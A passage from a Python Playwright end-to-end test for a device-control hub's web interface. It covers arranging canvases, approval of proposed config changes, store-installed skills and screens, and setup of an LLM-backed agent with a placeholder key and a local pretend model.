        await one.click(); await cv.locator("#panel h2", has_text="Toggle").wait_for()
        await owner.wait_for_timeout(300)
        check("while arranging, touching a piece chooses it and does not use it", (await state("sim-switch"))["switch/outlet/1/on"] is outlet and await cv.locator("#setKey").input_value() == "switch/outlet/1/on")
        back = cv.locator("#board .slot", has_text="Band back")
        await back.click(); await cv.locator("#panel h2", has_text="Button").wait_for(); await owner.wait_for_timeout(700)
        was = await cells(back)
        box = await back.bounding_box()
        await owner.mouse.move(box["x"] + 30, box["y"] + 30); await owner.mouse.down()
        await owner.mouse.move(box["x"] + 30, box["y"] + 30 + 68 * 2, steps=6); await owner.mouse.up()
        await owner.wait_for_timeout(300)
        check("dragging the chosen piece moves it by whole cells", [was, await cells(back)] == ["3 / span 2 | 6 / span 1", "3 / span 2 | 8 / span 1"], f"{was} -> {await cells(back)}")
        await cv.locator("#undo").click()
        check("Undo puts it back", await cells(back) == was and await cv.locator("#undo").is_disabled(), await cells(back))
        await back.click(); await owner.wait_for_timeout(700)
        grip = await cv.locator("#board .slot.sel .grip").bounding_box(); wide = (await back.bounding_box())["width"]
        await owner.mouse.move(grip["x"] + 10, grip["y"] + 10); await owner.mouse.down()
        await owner.mouse.move(grip["x"] + 10 - wide / 2, grip["y"] + 10 + 68, steps=6); await owner.mouse.up()
        await owner.wait_for_timeout(300)
        check("dragging its corner sizes it", await cells(back) == "3 / span 1 | 6 / span 2", await cells(back))
        await back.focus(); await owner.keyboard.press("ArrowLeft"); await owner.wait_for_timeout(200)
        check("and the arrow keys move it too", await cells(cv.locator("#board .slot", has_text="Band back")) == "2 / span 1 | 6 / span 2", await cells(cv.locator("#board .slot", has_text="Band back")))
        check("two pieces left on the same cell are marked, so it is seen before it is kept", await cv.locator("#board .slot.clash").count() == 2, str(await cv.locator("#board .slot.clash").count()))
        # A new piece is tied to something by choosing from what the devices have.
        await cv.locator("#addPiece").select_option("slider"); await cv.locator("#pickFind").wait_for()
        await cv.locator("#pickFind").fill("input 3 bus 2 level")
        found = await cv.locator("#pickList .pick").all_inner_texts()
        check("adding a piece asks what to tie it to, from what the screen's devices have", len(found) == 1 and "Send level, input 3, bus 2" in found[0] and "console/input/3/bus/2/level" in found[0], str(found[:3]))
        await cv.locator("#pickFind").fill("input meter 3")
        check("a device's meters are not offered to a slider", await cv.locator("#pickList .pick", has_text="Input meter").count() == 0)
        await cv.locator("#picker button", has_text="Close").click()
        await cv.locator("#addPiece").select_option("meter"); await cv.locator("#pickFind").wait_for()
        await cv.locator("#pickFind").fill("input meter 3")
        found = await cv.locator("#pickList .pick").all_inner_texts()
        check("they are offered to a meter, by name, from what the device says it has", len(found) == 1 and "Input meter, input 3" in found[0] and "console/input/3/meter" in found[0], str(found[:3]))
        await cv.locator("#picker button", has_text="Close").click()
        await cv.locator("#addPiece").select_option("slider"); await cv.locator("#pickFind").wait_for()
        await cv.locator("#pickFind").fill("input 3 bus 2 level")
        await cv.locator("#pickList .pick").first.click(); await cv.locator("#panel h2", has_text="Slider").wait_for()
        check("the new piece is on the canvas, chosen, in the first place it fits", await cv.locator("#setKey").input_value() == "console/input/3/bus/2/level" and await cv.locator("#board .slot.sel .slider").count() == 1)
        check("nothing has reached the hub yet", on_disk("run-sheet") == before)
        if shots: await owner.screenshot(path=f"{shots}/11-canvas-arranging.png")
        await cv.locator("#done").click(); await cv.locator("#arrange").wait_for()
        after = on_disk("run-sheet")["pages"][0]["pieces"]
        check("Done keeps the canvas, as the same kind of file anyone could have written", [p["at"] for p in after if p.get("title") == "Band back"] == [[2, 6, 1, 2]] and any(p.get("key") == "console/input/3/bus/2/level" and p["type"] == "slider" for p in after) and len(after) == len(before["pages"][0]["pieces"]) + 1, json.dumps(after)[-400:])
        made = next((p for p in after if p.get("key") == "console/input/3/bus/2/level"), {})
        check("a slider put on a canvas is a whole strip: it takes the name, the label and the meter of the input it belongs to", [made.get(k) for k in ("title", "tint", "icon", "meter")] == [{"key": f"console/input/3/{k}"} for k in ("name", "color", "icon", "meter")], str(made))
        strip = cv.locator("#board .slider.metered", has_text="Input 3")
        await strip.wait_for(timeout=8000)
        check("and the canvas is in use again, with the new piece on it", not await cv.locator("#bar").is_visible() and await cv.locator("#board .cell").count() == 0)
        # The strip: its name on the color of the input's label, over both the slider and the meter beside it.
        await owner.wait_for_timeout(600)
        laid = await strip.evaluate("""e => { const r = (q) => e.querySelector(q).getBoundingClientRect(); const n = r('.name'), t = r('.lanes > .track'), m = r('.meter.beside');
          return [getComputedStyle(e.querySelector('.name')).backgroundColor, n.left <= t.left, n.right >= m.right, n.bottom <= t.top, m.left > t.right, e.querySelector('.meter.beside').classList.contains('live')]; }""")
        check("its name is on the color of the input's label, across the top, over the slider and over a meter that stands beside it", laid == ["rgb(138, 143, 152)", True, True, True, True, True], str(laid))
        check("a label with no picture on it shows none", await strip.locator(".pic").is_hidden())
        put = """(e, pairs) => { for (const [k, v] of pairs) parent.postMessage({ type: "set", plugin: "sim-console", key: "console/input/3/" + k, value: v, ref: "strip-" + k + v }, "*"); }"""
        await strip.evaluate(put, [["color", "2"], ["icon", "1"]]); await owner.wait_for_timeout(900)
        look = await strip.evaluate("""e => { const n = e.querySelector('.name'), p = e.querySelector('.pic');
          const probe = document.createElement('i'); probe.style.color = 'var(--on-accent)'; e.append(probe); const dark = getComputedStyle(probe).color; probe.remove();
          return [getComputedStyle(n).backgroundColor, getComputedStyle(n).color === dark, p.hidden, (getComputedStyle(p).webkitMaskImage || getComputedStyle(p).maskImage).slice(0, 31), p.title]; }""")
        check("when the label changes on the device the strip follows: its new color, ink that reads on it, and the picture its driver ships", look == ["rgb(229, 72, 77)", True, False, 'url("data:image/svg+xml;base64,', "Microphone"], str(look))
        if shots: await owner.screenshot(path=f"{shots}/11b-canvas-strip.png")
        await strip.evaluate(put, [["color", "1"], ["icon", "0"]]); await owner.wait_for_timeout(600)
        check("and goes back when the label does", await strip.locator(".pic").is_hidden() and await strip.locator(".name").evaluate("e => getComputedStyle(e).backgroundColor") == "rgb(138, 143, 152)")
        # Cancel loses what was done, after asking once.
        await cv.locator("#arrange").click(); await cv.locator("#board .cell").first.wait_for()
        await cv.locator("#board .slot", has_text="Band back").click(); await cv.locator("#removePiece").click()
        await cv.locator("#cancel").click()
        check("Cancel asks before losing changes", await cv.locator("#cancel").inner_text() == "Discard changes?" and await cv.locator("#bar").is_visible())
        await cv.locator("#cancel").click(); await cv.locator("#arrange").wait_for()
        check("and then nothing is kept", on_disk("run-sheet")["pages"][0]["pieces"] == after and await cv.locator("#board button.piece", has_text="Band back").count() == 1)
        # A canvas from nothing: named, a group that repeats, and a second page.
        await cv.locator("#switchName").click(); await cv.locator("#newCanvas").click(); await cv.locator("#startEmpty").click(); await cv.locator("#setName").wait_for()
        await cv.locator("#setName").fill("Video desk"); await cv.locator("#setName").blur()
        await cv.locator("#addPiece").select_option("button"); await cv.locator("#pickFind").fill("outlet 1 on")
        await cv.locator("#pickList .pick").first.click(); await cv.locator("#groupPiece").click()
        await cv.locator("#panel .field", has_text="Repeats").locator("select").select_option("range")
        await cv.locator("#setTo").fill("4"); await cv.locator("#setTo").blur()
        await cv.locator("#board .slot[data-path^='1/1']").nth(1).click(); await cv.locator("#panel h2", has_text="Button").wait_for()
        await cv.locator("#panel .parts select").first.select_option("{n}")
        await cv.locator("#panel .field", has_text="Name").get_by_role("button", name="Use value").click()
        await cv.locator("#pickFind").fill("outlet name 1"); await cv.locator("#pickList .pick").first.click()
        await cv.locator("#panel .parts select").nth(1).select_option("{n}") if await cv.locator("#panel .parts select").count() > 1 else None
        await cv.locator("#addPage").click(); await cv.locator("#setPage").fill("Lamp"); await cv.locator("#setPage").blur()
        await cv.locator("#addPiece").select_option("clock")
        # A countdown is added by hand too, and says what it counts down to where it can be changed.
        await cv.locator("#addPiece").select_option("countdown")
        await cv.locator("#setUntil").fill("18:45"); await cv.locator("#setUntil").press("Tab")
        if shots: await owner.screenshot(path=f"{shots}/11b-canvas-new.png")
        await cv.locator("#done").click(); await cv.locator("#arrange").wait_for()
        made = on_disk("video-desk")
        added = made["pages"][1]["pieces"]
        check("a countdown added by hand counts down to the time typed for it", any(x["type"] == "countdown" and x["until"] == "18:45" for x in added), json.dumps(added))
        row = made["pages"][0]["pieces"][0]
        check("a new canvas is kept under a file name made from its name", made["name"] == "Video desk" and [p["name"] for p in made["pages"]] == ["Page 1", "Lamp"] and made["pages"][1]["pieces"][0]["type"] == "clock", json.dumps(made)[:300])
        check("a piece put in a group and repeated is written once, with the item's name in its key", row["type"] == "group" and row["repeat"] == {"as": "n", "from": 1, "to": 4} and row["pieces"][0]["key"] == "switch/outlet/{n}/on", json.dumps(row))
        await cv.locator("#board button.piece").nth(3).wait_for(timeout=8000)
        check("and it is drawn four times, opened as soon as it is kept", await cv.locator("#board button.piece").count() == 4 and await cv.locator("#switchList [aria-current]").get_attribute("data-id") == "video-desk", str(await cv.locator("#board button.piece").all_inner_texts()))

        # Deleting a canvas is in Edit, under Settings, and asks twice.
        await cv.locator("#arrange").click(); await cv.locator("#canvasSheet").click()
        await cv.locator("#deleteCanvas").click()
        check("Delete canvas asks to be confirmed", await cv.locator("#deleteCanvas").inner_text() == "Confirm delete" and await cv.locator("#switchList [data-id='video-desk']").count() == 1)
        await cv.locator("#deleteCanvas").click(); await cv.locator("#arrange").wait_for()
        await cv.locator("#switchList [data-id='video-desk']").wait_for(state="detached", timeout=8000)
        check("confirmed, the canvas is gone, and another one is shown", await cv.locator("#switchList [aria-current]").get_attribute("data-id") != "video-desk")

        # --- Someone who can only write files proposes a change. The hub does what is safe, and asks about the rest ---
        await owner.goto(base + "/admin/hub"); await owner.wait_for_selector("#secConfig:not([hidden]) #configTrust")
        folder = re.search(r"in (.+)/devices\.", await owner.locator("#configWhere").inner_text()).group(1)
        check("a hub starts out strict about what files may do", "Strict:" in await owner.locator("#configTrust").inner_text())
        path = os.path.join(folder, "devices", "sim-switch.json")
        with open(path) as f: device = json.load(f)
        check("the file says what the hub holds, and no more", device["control"] is True and device["name"] == "Simulated switch", str(device))
        device["control"] = False
        device["reach"]["allowed"] = device["reach"]["allowed"] + ["10.0.0.7:9000"]
        with open(path, "w") as f: json.dump(device, f)
        await owner.goto(base + "/admin")
        await owner.locator("#needs .need", has_text="2 config changes pending, 1 requiring approval.").wait_for(timeout=20000)
        check("Home says the files propose something, and how much of it needs a yes", True)
        await owner.locator("#needs .need", has_text="config changes").locator("a.open").click()
        await owner.wait_for_selector("#configList .change")
        told = await owner.locator("#configList").inner_text()
        check("the Hub place says each change in words, and which one waits", "Disable control of Simulated switch" in told and "Allow Simulated switch to connect to 10.0.0.7:9000 (local network)" in told and told.count("Requires approval") == 1 and told.count("Ready to apply") == 1, told)
        if shots: await owner.screenshot(path=f"{shots}/9-config-proposed.png", full_page=True)
        await owner.click("#configApply")
        asked = await owner.locator("#dlgBody").inner_text()
        check("applying shows what will be done, and it is only the change that hands out nothing", "Disable control of Simulated switch" in asked and "10.0.0.7" not in asked, asked)
        await confirm(); await owner.click("#dlgOk"); await owner.wait_for_selector("#dlg:not([open])", state="attached")
        await owner.wait_for_function("() => document.querySelectorAll('#configList .change').length === 1")
        drivers = (await (await owner_ctx.request.get(base + "/admin/api/all")).json())["drivers"]
        switch = next(d for d in drivers if d["id"] == "sim-switch")
        check("what was safe is done, and what hands out power is not", switch["mode"] == "listen" and not any("10.0.0.7" in g["words"] for g in switch["grants"]), str(switch["grants"]))
        await owner.locator("#configList .change").get_by_role("button", name="Approve").click()
        check("saying yes shows exactly what is being said yes to", "connect to 10.0.0.7:9000 (local network)" in await owner.locator("#dlgBody").inner_text())
        await confirm(); await owner.click("#dlgOk"); await owner.wait_for_selector("#dlg:not([open])", state="attached")
        await owner.locator("#configList .status.ok", has_text="In sync. No pending changes.").wait_for(timeout=15000)
        drivers = (await (await owner_ctx.request.get(base + "/admin/api/all")).json())["drivers"]
        switch = next(d for d in drivers if d["id"] == "sim-switch")
        check("after the yes, the device holds it", any("10.0.0.7" in g["words"] for g in switch["grants"]), str(switch["grants"]))
        await owner.locator("#configTrust").get_by_role("button", name="Change").click()
        await owner.locator("#dlgBody label.check", has_text="Trusted for 1 hour").locator("input").check()
        await confirm(); await owner.click("#dlgOk"); await owner.wait_for_selector("#dlg:not([open])", state="attached")
        await owner.locator("#configTrust", has_text="Returns to strict in 60 minutes").wait_for(timeout=10000)
        check("trusting can be turned on for an hour, and the page says when it ends", "Trusted for 1 hour" in await owner.locator("#configTrust").inner_text())
        if shots: await owner.screenshot(path=f"{shots}/9b-config-trusting.png", full_page=True)

        # --- Skills: written ways of doing a job, which the agent is offered ---
        async def ok_dialog():
            await confirm(); await owner.click("#dlgOk"); await owner.wait_for_selector("#dlg:not([open])", state="attached")
        await owner.goto(base + "/admin/hub"); await owner.wait_for_selector("#secSkills .skill")
        came = owner.locator("#secSkills .skill[data-skill='explain-a-change']")
        told = await came.inner_text()
        check("Settings lists the skill that comes with the hub, what it is for and what it needs", "Explain a change" in told and "Use when someone asks why" in told and "Came with Skillfully" in told and "Requires: the log" in told, told)
        check("and one that came with the hub is the store's like any other: it can be removed", await came.locator("button", has_text="Remove").count() == 1)
        await owner.click("#skillAdd"); await owner.wait_for_selector("#skillShelf .skill[data-skill='before-a-service']")
        check("Add skill lists what the store has, and nothing is chosen yet", "Before a service" in await owner.locator("#skillShelf").inner_text() and await owner.locator("#dlgOk").is_disabled())
        await owner.click("#skillShelf .skill[data-skill='before-a-service'] button"); await owner.wait_for_selector("#skillRest:not([hidden]) details.skill-text")
        shown = await owner.locator("#skillRest").inner_text()
        check("choosing one shows what it is for, what it needs, and that it adds no access", "Use when asked whether everything is ready" in shown and "Requires: any device." in shown and "It adds no access" in shown and "Built by the store" in shown, shown)
        await owner.click("#skillRest details.skill-text summary")
        words = owner.locator("#skillRest details.skill-text pre")
        check("and every word of it can be read first, as text", "Never change a value." in await words.inner_text() and await words.locator("*").count() == 0)
        await ok_dialog()
        added = owner.locator("#secSkills .skill[data-skill='before-a-service']")
        await added.wait_for()
        told = await added.inner_text()
        check("added, it is listed as from the store, with a Remove", "Version 1.0.0" in told and "From the store" in told and await added.locator("button", has_text="Remove").count() == 1, told)
        check("and the page says it was added", "Added Before a service." in await owner.locator("#skillsMsg").inner_text())
        await owner.click("#skillAdd"); await owner.wait_for_selector("#skillShelf .skill[data-skill='before-a-service']")
        again = owner.locator("#skillShelf .skill[data-skill='before-a-service'] button")
        check("the store's list then says it is installed", await again.inner_text() == "Installed" and await again.is_disabled())
        await owner.keyboard.press("Escape"); await owner.wait_for_selector("#dlg:not([open])", state="attached")
        await added.locator("button", has_text="Remove").click(); await ok_dialog()
        await owner.wait_for_function("() => !document.querySelector(\"#secSkills .skill[data-skill='before-a-service']\")")
        check("removed, it is gone and the one that came with the hub is still there", await owner.locator("#secSkills .skill").count() == 1)
        said = await (await owner_ctx.request.get(base + "/admin/api/log?kind=devices")).json()
        titles = [x["title"] + ": " + x.get("about", "") for x in said["lines"] if x["title"].startswith("Skill ")]
        check("and both are in the log as what they were", titles[:2] == ["Skill removed: Before a service", "Skill added: Before a service"], str(titles))

        # --- Screens from the store: added, opened, replaced by a newer one, and removed ---
        await owner.goto(base + "/admin/screens"); await owner.wait_for_selector("#screens .item")
        built_in = owner.locator("#screens .item[data-screen='controls']")
        told = await built_in.inner_text()
        check("Screens says which version each screen is and that it came with the hub, and one that did can be removed like any other", "Version " in told and "Came with Skillfully" in told and await built_in.locator("button", has_text="Remove").count() == 1, told)
        await owner.click("#screenAdd"); await owner.wait_for_selector("#screenShelf .item[data-screen='stage-list']")
        check("Add screen lists what the store has, and nothing is chosen yet", "Stage list" in await owner.locator("#screenShelf").inner_text() and await owner.locator("#dlgOk").is_disabled())
        await owner.click("#screenShelf .item[data-screen='stage-list'] button"); await owner.wait_for_selector("#screenRest:not([hidden]) h4")
        seen = await owner.locator("#screenRest").inner_text()
        check("choosing one shows what it can use and where it is from, and says it gets only what is chosen here", "Any device: read only" in seen and "See the list" in seen and "It gets only what you choose here" in seen and "Built by the store" in seen, seen)
        offered = [await l.inner_text() for l in await owner.locator("#setupDevices label.check").all()]
        roles_offered = await owner.locator("#setupRoles").inner_text()
        check("and the same page is where its devices and the roles that may use it are chosen, with the role it suggests", "Simulated board" in offered and "Musician" in roles_offered and "Make the role “Stage hand”, with: See the list" in roles_offered and await owner.locator("#screenRest input:checked").count() == 0, str(offered) + roles_offered)
        await owner.locator("#setupDevices label.check", has_text="Simulated board").locator("input").check()
        await owner.locator("#setupRoles .offer label.check", has_text="Musician").locator("input").check()
        if shots: await owner.screenshot(path=f"{shots}/15b-screen-from-store.png", full_page=True)
        await ok_dialog()
        listed = owner.locator("#screens .item[data-screen='stage-list']")
        await listed.wait_for()
        told = await listed.inner_text()
        check("added, it is listed as from the store, with a Remove and the device chosen for it", "Version 1.0.0" in told and "From the store" in told and await listed.locator("button", has_text="Remove").count() == 1 and "Simulated board" in told, told)
        check("and the page says back what was chosen", "Added Stage list, with 1 device for Musician." in await owner.locator("#screensMsg").inner_text(), await owner.locator("#screensMsg").inner_text())
        granted = await owner.evaluate("async () => (await (await fetch('/admin/api/all')).json()).roles.find((r) => r.name === 'Musician').grants['stage-list']")
        check("the role was given what was ticked, and nothing else changed for it", granted == ["see"], str(granted))
        # Someone has it open while a newer one takes its place.
        watcher = await owner_ctx.new_page()
        await watcher.goto(base + "/s/stage-list")
        stage = watcher.frame_locator("#screen")
        await stage.locator("#devices li", has_text="Simulated board").wait_for(timeout=8000)
        check("it opens like any screen, shut in its frame, and is told of the device it was given", await stage.locator("#v").inner_text() == "Stage list 1.0.0" and await watcher.locator("#screen").get_attribute("sandbox") is not None)
        urllib.request.build_opener(urllib.request.ProxyHandler({})).open(f"http://127.0.0.1:{os.environ.get('STORE_PORT', '7008')}/publish-newer-screen").read()
        up = owner.locator("#screens .item[data-screen='stage-list'] button", has_text="Update to 1.1.0")
        for _ in range(40):
            await owner.reload(); await owner.wait_for_selector("#screens .item[data-screen='stage-list']")
            if await up.count(): break
            await owner.wait_for_timeout(500)
        check("when the store has a newer one, the screen offers the update", await up.count() == 1)
        await up.click(); await owner.wait_for_selector("#screenRest h4")
        seen = await owner.locator("#screenRest").inner_text()
        check("before it is replaced, what the newer one could do that this one cannot is set out", "What changes: it can do more" in seen and "Can now use: Any device: read and change" in seen and "“See the list” would allow more" in seen and "replaces 1.0.0" in seen, seen)
        if shots: await owner.screenshot(path=f"{shots}/15c-screen-update.png")
        await ok_dialog()
        await owner.wait_for_function("() => document.querySelector(\"#screens .item[data-screen='stage-list']\")?.textContent.includes('Version 1.1.0')")
        await stage.locator("#v", has_text="1.1.0").wait_for(timeout=15000)
        check("replaced, it keeps its device, and the page that had it open shows the new one by itself", await stage.locator("#devices li", has_text="Simulated board").count() == 1 and "Updated Stage list to 1.1.0." in await owner.locator("#screensMsg").inner_text())
        await owner.locator("#screens .item[data-screen='stage-list'] button", has_text="Remove").click(); await ok_dialog()
        await owner.wait_for_function("() => !document.querySelector(\"#screens .item[data-screen='stage-list']\")")
        await watcher.wait_for_url(lambda u: "/s/stage-list" not in u, timeout=15000)
        check("removed, it is gone from the list, and the page that had it open is sent somewhere else", "/s/stage-list" not in watcher.url and await owner.locator("#screens .item[data-screen='controls']").count() == 1)
        left = await owner.evaluate("async () => 'stage-list' in (await (await fetch('/admin/api/all')).json()).roles.find((r) => r.name === 'Musician').grants")
        check("and the role no longer allows anything on it", left is False, str(left))
        await watcher.close()
        said = await (await owner_ctx.request.get(base + "/admin/api/log?kind=devices")).json()
        titles = [x["title"] + ": " + x.get("about", "") for x in said["lines"] if x["title"].startswith("Screen ")]
        check("and all three are in the log as what they were", titles[:3] == ["Screen removed: Stage list", "Screen updated: Stage list", "Screen added: Stage list"], str(titles))

        # --- The agent: someone on the team who is not a person ---
        secret_key = "sk-browser-test-key-123456"
        await owner.goto(base + "/admin/hub"); await owner.wait_for_selector("#agentMake")
        check("the Hub place says what an agent is before there is one", "team member backed by a language model" in await owner.locator("#secAgent").inner_text())
        await owner.click("#agentMake"); await owner.fill("#agentName", "Robin"); await ok_dialog()
        await owner.wait_for_selector("#agentStatus")
        told = await owner.locator("#secAgent").inner_text()
        check("made, it is off with no roles and no key, says so, and cannot be turned on yet", "Disabled" in told and "No roles. It has no access" in told and "Not set. Get an API key" in told and await owner.locator("#agentTurn").is_disabled(), told)
        await owner.click("#agentKeySet"); await owner.fill("#agentKey", secret_key); await ok_dialog()
        await owner.wait_for_function("() => document.querySelector('#secAgent').innerText.includes('Hidden.')")
        everything = await (await owner_ctx.request.get(base + "/admin/api/all")).text()
        check("its key is kept and never shown again: not on the page, and not in what the page is told", secret_key not in await owner.content() and secret_key not in everything and '"keySet":true' in everything)
        await owner.click("#agentTurn"); await ok_dialog()
        await owner.locator("#agentStatus", has_text="Enabled").wait_for(timeout=8000)
        check("with a key it can be turned on, after a yes", True)
        if shots: await owner.screenshot(path=f"{shots}/12-agent.png", full_page=True)
        await place("People"); await owner.wait_for_selector("#people .item")
        robin = owner.locator("#people .item", has=owner.locator("h3", has_text="Robin"))
        await more(robin)
        check("under People it is one of the team, marked as the agent, with roles to give and no way to sign in", "Agent" in await robin.inner_text() and await robin.get_by_role("button", name="Roles").count() == 1 and await robin.get_by_role("button", name="Invite").count() == 0 and await robin.get_by_role("button", name="Reset sign-in").count() == 0, await robin.inner_text())

        # --- Asking it something. It thinks with a pretend model on this computer. ---
        model = f"http://127.0.0.1:{os.environ.get('MODEL_PORT', '7009')}"
        heard = lambda: json.loads(urllib.request.build_opener(urllib.request.ProxyHandler({})).open(model + "/heard").read())
        await place("Settings"); await owner.wait_for_selector("#agentStatus")
        told = await owner.locator("#secAgent").inner_text()
        check("on, it can be asked something, and the card says it can see no devices yet and how to change that", await owner.locator("#agentAsk").is_visible() and "No devices. Assign a role" in told, told)
        await owner.click("#agentModelSet"); await owner.fill("#agentAddress", model); await ok_dialog()
        await owner.wait_for_function("(m) => document.querySelector('#secAgent').innerText.includes(m.replace('http://', ''))", arg=model)
        await owner.fill("#agentQuestion", "Is anything not working?"); await owner.click("#agentAskGo")
        await owner.locator("#agentSaid.said").wait_for(timeout=15000)
        check("with no roles it looks, sees nothing, and says so", await owner.locator("#agentSaid").inner_text() == "I cannot see any devices yet." and "Listed devices: none accessible" in await owner.locator("#agentLooked").inner_text(), await owner.locator("#agentAnswer").inner_text())
        # Given a musician's role, it sees what a musician with no mix of their own sees: the names on the board.
        await place("People"); await owner.wait_for_selector("#people .item")
        await robin.get_by_role("button", name="Roles").click()
        await owner.locator("#dlgBody label.check", has_text="Musician").locator("input").check()
        await ok_dialog()
        await place("Settings"); await owner.locator("#secAgent", has_text="Access").wait_for()
        await owner.wait_for_function("() => /Access\\s+Simulated board\\./.test(document.querySelector('#secAgent').innerText)")
        check("given a role, the card names the devices it can now see", True)
        await owner.fill("#agentQuestion", "Is anything not working?"); await owner.press("#agentQuestion", "Enter")
        await owner.locator("#agentSaid.said", has_text="Simulated board").wait_for(timeout=15000)
        answer = await owner.locator("#agentAnswer").inner_text()
        check("asked again, it answers from what it can see, and the page says what it looked at and what that cost", "I can see Simulated board (48 values). Nothing looks wrong." in answer and "Listed devices: Simulated board" in answer and "2 model requests, 1,880 tokens" in answer, answer)
        await owner.fill("#agentQuestion", "And now?")
        await owner.wait_for_timeout(4600)
        check("the answer and a question being typed stay put while the page keeps itself current", "Nothing looks wrong." in await owner.locator("#agentSaid").inner_text() and await owner.input_value("#agentQuestion") == "And now?")
        h = heard()
        check("its model heard the key in the one place it belongs, and no person's name at all", h["asked"] == 4 and set(h["keys"]) == {secret_key} and secret_key not in h["text"] and "Sam" not in h["text"] and "Evan" not in h["text"], str(h["keys"]))
        if shots: await owner.screenshot(path=f"{shots}/13-agent-asked.png", full_page=True)

        # --- Which version this is ---
        await place("Settings"); await owner.wait_for_selector("#version .item")
        check("the Hub place says which version is running, and a hub run from its source says it is not updated by a button", "Running from source" in await owner.locator("#secVersion").inner_text() and await owner.locator("#versionGo").count() == 0)

        # --- Choosing its model from what its key can use ---
        await place("Settings"); await owner.wait_for_selector("#agentModelSet")
        await owner.click("#agentModelSet")
        await owner.locator("#agentModel option", has_text="Pretend Large 2 (pretend-large-2)").wait_for(state="attached", timeout=8000)
        options = await owner.locator("#agentModel option").all_inner_texts()
        check("the model is chosen from a list the hub asked the model's service for, with the one in use kept in it", options == ["claude-sonnet-5-5 (current)", "Pretend Large 2 (pretend-large-2)", "Pretend Small 2 (pretend-small-2)", "Other…"] and await owner.locator("#agentModelOther").is_hidden(), str(options))
        check("choosing a model asks for no PIN, and changing where the key is sent does", await owner.locator("#confirm").count() == 0)
        if shots: await owner.screenshot(path=f"{shots}/13b-agent-model.png")
        await owner.select_option("#agentModel", "pretend-small-2")
        await owner.click("#dlgOk"); await owner.wait_for_selector("#dlg:not([open])", state="attached")
        await owner.wait_for_function("() => document.querySelector('#secAgent').innerText.includes('pretend-small-2 · ')")
        check("the chosen model is the agent's model", True)
        await owner.click("#agentModelSet")
        await owner.locator("#agentModel option", has_text="Pretend Large 2").wait_for(state="attached", timeout=8000)
        await owner.select_option("#agentModel", label="Other…")
        await owner.fill("#agentModelOther", "claude-sonnet-5-5")
        await owner.click("#dlgOk"); await owner.wait_for_selector("#dlg:not([open])", state="attached")
        await owner.wait_for_function("() => document.querySelector('#secAgent').innerText.includes('claude-sonnet-5-5 · ')")
        check("a model that is not in the list can still be typed", True)
        # Which API the agent's provider speaks is chosen in the same place as its model and endpoint.
        await owner.click("#agentModelSet"); await owner.wait_for_selector("#agentSpeaks")
        check("an agent is asked through the Messages API until told otherwise", await owner.input_value("#agentSpeaks") == "messages")
        await owner.select_option("#agentSpeaks", "chat")
        # The list of models may still be on its way. When it lands it must not take this note away.
        await owner.wait_for_timeout(1500)
        check("choosing the other API says its models can be chosen once that is saved", "that provider's models" in await owner.locator("#agentModelNote").inner_text())
        await owner.locator("#dlgForm button[value='cancel']").click(); await owner.wait_for_selector("#dlg:not([open])", state="attached")

        # How far one question may go is on the card, and is changed there.
        check("the agent's card shows its max steps and max output tokens", "Max steps: 12 · Max output tokens: 8,192 · Time limit: 5 min" in await owner.locator("#secAgent").inner_text())
        await owner.click("#agentLimitsSet"); await owner.fill("#agentSteps", "20"); await owner.fill("#agentTokens", "16000"); await owner.fill("#agentSeconds", "600"); await ok_dialog()
        await owner.wait_for_function("() => document.querySelector('#secAgent').innerText.includes('Max steps: 20 · Max output tokens: 16,000 · Time limit: 10 min')")
        check("the limits are changed from the card, and it says the new ones", True)
        if shots: await owner.locator("#secAgent").screenshot(path=os.path.join(shots, "13b-agent-limits.png"))

        # A second agent, for someone with a key of their own. The first stays the default.
        check("one agent answers everyone who may ask", "Everyone who may ask." in await owner.locator("#secAgent").inner_text())
        await owner.click("#agentAdd"); await owner.fill("#agentName", "Kit"); await ok_dialog()
        await owner.wait_for_selector("#agentWhich")
        options = await owner.locator("#agentWhich option").all_text_contents()
        check("the card chooses between the agents, and says which is the default", options == ["Robin (default)", "Kit"], str(options))
        told = await owner.locator("#agent").inner_text()
        check("a new agent is shown once made: the default's roles, no key, off, and nobody's until it is given", "Nobody yet" in told and "Not set" in told and "Disabled" in told and "No roles" not in told, told[:400])
        if shots: await owner.locator("#secAgent").screenshot(path=os.path.join(shots, "13c-agents.png"))
        await place("People")
        sam_row = owner.locator("#people .item", has_text="Sam")
        await more(sam_row); await sam_row.get_by_role("button", name="Agent", exact=True).click()
        await owner.select_option("#personAgent", label="Kit"); await ok_dialog()
        await owner.locator("#people .item", has_text="Agent: Kit").wait_for(timeout=8000)
        check("a person is given the other agent under People, and their row says so", "Sam" in await owner.locator("#people .item", has_text="Agent: Kit").inner_text())
        await more(sam_row); await sam_row.get_by_role("button", name="Agent", exact=True).click()
        await owner.select_option("#personAgent", label="Robin (default)"); await ok_dialog()
        await owner.locator("#people .item", has_text="Agent: Kit").wait_for(state="detached", timeout=8000)
        check("given the default again, nothing is said: the default is what everyone has", True)
        await place("Settings"); await owner.select_option("#agentWhich", label="Robin (default)")

        # --- Talking to it, on a screen of its own ---
        await owner.goto(base + "/s/ask")
        ask = owner.frame_locator("#screen")
        await ask.locator("#name", has_text="Ask Robin").wait_for(timeout=8000)
        check("the Ask screen names the agent, says what it answers from, and offers a place to start", "Ready" in await ask.locator("#linkText").inner_text() and await ask.locator(".start button").count() == 2 and await ask.locator("#fresh").is_hidden())
        if shots: await owner.screenshot(path=f"{shots}/14-ask-empty.png")
        await ask.locator("#q").fill("Is anything not working?"); await ask.locator("#q").press("Enter")
        await ask.locator(".theirs", has_text="Nothing looks wrong.").wait_for(timeout=15000)
        await ask.locator("#send", has_text="Ask").wait_for()
        said = await ask.locator("#talk").inner_text()
        check("asked, the question, what it looked at and its answer are shown in order, and the box is cleared", said.index("Is anything not working?") < said.index("Listed devices: Simulated board") < said.index("I can see Simulated board (48 values). Nothing looks wrong.") and await ask.locator("#q").input_value() == "" and await ask.locator(".waiting").count() == 0, said)
        check("what the agent says is shown as words and never run", await ask.locator("#talk img, #talk script, #talk a").count() == 0)
        if shots: await owner.screenshot(path=f"{shots}/15-ask.png")
        await owner.reload()
        ask = owner.frame_locator("#screen")
        await ask.locator(".theirs", has_text="Nothing looks wrong.").wait_for(timeout=8000)
        check("come back to, the conversation is still there", await ask.locator(".mine").count() == 1 and await ask.locator("#fresh").is_visible())
        await ask.locator("#fresh").click()
        await ask.locator(".start").wait_for()
        check("Start over empties it", await ask.locator(".mine, .theirs").count() == 0)
        # --- Having it do something: it asks, in the hub's words, and only a yes does it ---
        await owner.goto(base + "/admin/people"); await owner.wait_for_selector("#people .item")
        await robin.get_by_role("button", name="Assign").click()
